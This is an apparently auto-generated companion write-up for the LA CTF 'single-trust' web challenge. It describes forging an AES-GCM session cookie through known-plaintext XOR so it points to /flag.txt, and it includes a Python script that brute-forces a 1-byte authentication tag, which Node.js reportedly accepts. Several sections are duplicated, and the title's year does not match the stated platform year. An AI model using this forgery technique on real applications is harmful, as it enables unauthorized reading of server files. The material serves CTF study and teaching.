# single-trust Writeup (LA CTF 2025)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5DD59AC24A1ED8BD`
> Repository: hax1ng/LACTF2026
> Original path: web/single_trust/README.md
> Source: https://github.com/hax1ng/LACTF2026/blob/53a87adf323c6e03326965f13b4286ea2867df82/web/single_trust/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** LACTF 2026
**Difficulty:** 

## Description

We're given a simple pastebin app. When you visit it, you get a cookie that looks like this: The cookie contains three parts separated by dots: 1. IV (Initialization Vector) - random bytes for encryption 2. Auth Tag - proves the data hasn't been tampered with 3. Ciphertext - the encrypted data The encrypted data is JSON containing a file path: When you visit the page, the server decrypts your cookie and reads whatever file is in tmpfile. The goal? Make it read /flag.txt instead.

## Concept

The initial analysis (and most writeups) say Node.js accepts 4-byte auth tags instead of the standard 16 bytes. That means: Standard: 2^128 possibilities (impossible to brute force) 4-byte: 2^32 = ~4 billion possibilities (doable with cloud infrastructure in ~24 hours) But 4 billion requests still takes forever from a normal connection. I was getting ~450 requests/second, which meant ~110 days to complete. Not great.

## Objective

Reproduce the documented solution for single-trust Writeup (LA CTF 2025) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The Challenge
- The "Patched" Backdoor
- The XOR Trick (Known-Plaintext Attack)
- The XOR Trick (Known-Plaintext Attack) (command 2)

## Tools

python, file

## Phases

### analysis: The Challenge

We're given a simple pastebin app. When you visit it, you get a cookie that looks like this: The cookie contains three parts separated by dots: 1. IV (Initialization Vector) - random bytes for encryption 2. Auth Tag - proves the data hasn't been tampered with 3. Ciphertext - the encrypted data The encrypted data is JSON containing a file path: When you visit the page, the server decrypts your cookie and reads whatever file is in tmpfile. The goal? Make it read /flag.txt instead.

Documented artifact:
auth=BASE64.BASE64.BASE64

**Expected:** {"tmpfile":"/tmp/pastestore/abc123..."}

### analysis: The "Patched" Backdoor

The challenge description mentions this is based on a 2023 challenge called "zero-trust" with a "backdoor patched out." Looking at the diff: The old version never called .final(), which means the authentication tag was never verified. You could just flip bits in the ciphertext and the server would happily decrypt garbage. The "fix" adds .final() which actually checks the auth tag. So we can't just tamper with the data anymore... or can we?

Documented artifact:
- res.locals.user = JSON.parse(cipher.update(ct).toString("utf8"));
+ res.locals.user = JSON.parse(Buffer.concat([cipher.update(ct), cipher.final()]).toString("utf8"));

### exploitation: The XOR Trick (Known-Plaintext Attack)

Here's the cool part. We know exactly what the plaintext looks like: We want it to be: Since AES-GCM uses XOR for encryption: We can compute: This gives us a ciphertext that decrypts to our target! But we still need a valid auth tag...

Documented artifact:
ciphertext = plaintext XOR keystream

**Expected:** {"tmpfile":"/tmp/pastestore/XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"}
                            ^-- 32 random hex characters
...
{"tmpfile":"/flag.txt"}

### exploitation: The XOR Trick (Known-Plaintext Attack) (command 2)

Here's the cool part. We know exactly what the plaintext looks like: We want it to be: Since AES-GCM uses XOR for encryption: We can compute: This gives us a ciphertext that decrypts to our target! But we still need a valid auth tag...

Documented artifact:
new_ciphertext = old_ciphertext XOR old_plaintext XOR new_plaintext

**Expected:** {"tmpfile":"/tmp/pastestore/XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"}
                            ^-- 32 random hex characters
...
{"tmpfile":"/flag.txt"}

### recon: The Real Discovery

While testing edge cases, I tried progressively shorter auth tags: Node.js accepts 1-byte authentication tags! That's only 256 possibilities. We can brute force that in seconds.

Documented artifact:
4-byte tag: works (expected)
3-byte tag: works (hmm...)
2-byte tag: works (wait what?)
1-byte tag: works (!!!)

### exploitation: The Exploit

After testing just 77 values (tag 0x4d), we hit the jackpot:

```python
import base64
import subprocess
import urllib.parse

# Get a valid cookie from the server
# Parse out: IV, original_tag, ciphertext

# XOR magic to create forged ciphertext
known = b'{"tmpfile":"/tmp/pastestore/'
target = b'{"tmpfile":"/flag.txt"}'

new_ciphertext = []
for i in range(len(target)):
    new_ciphertext.append(ciphertext[i] ^ known[i] ^ target[i])

# Brute force all 256 possible 1-byte tags
for tag_byte in range(256):
    tag = base64.b64encode(bytes([tag_byte])).decode()
    cookie = f"{iv_b64}.{tag}.{new_ct_b64}"

    response = requests.get(url, cookies={"auth": cookie})

    if "<REDACTED_FLAG>" in response.text:
        print(f"FLAG FOUND with tag <REDACTED_FLAG>!")
        print(response.text)
        break
```

### exploitation: The Exploit (command 2)

After testing just 77 values (tag 0x4d), we hit the jackpot:

Documented artifact:
<REDACTED_FLAG>

## Lessons Learned

- Don't roll your own crypto - The challenge author literally warns about this in the description.
- Test your assumptions - Everyone assumed 4-byte minimum because that's what the docs suggest.
- Actually testing revealed 1-byte works.
- Defense in depth - Even with "proper" auth tag verification, accepting short tags makes brute force feasible.
- GCM is tricky - It's a great mode when used correctly, but the devil is in the details (IV handling, tag length, nonce reuse, etc.)

## Source

- Repository: `hax1ng/LACTF2026`
- Path: `web/single_trust/README.md`
- Commit: `53a87adf323c6e03326965f13b4286ea2867df82`
- URL: https://github.com/hax1ng/LACTF2026/blob/53a87adf323c6e03326965f13b4286ea2867df82/web/single_trust/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
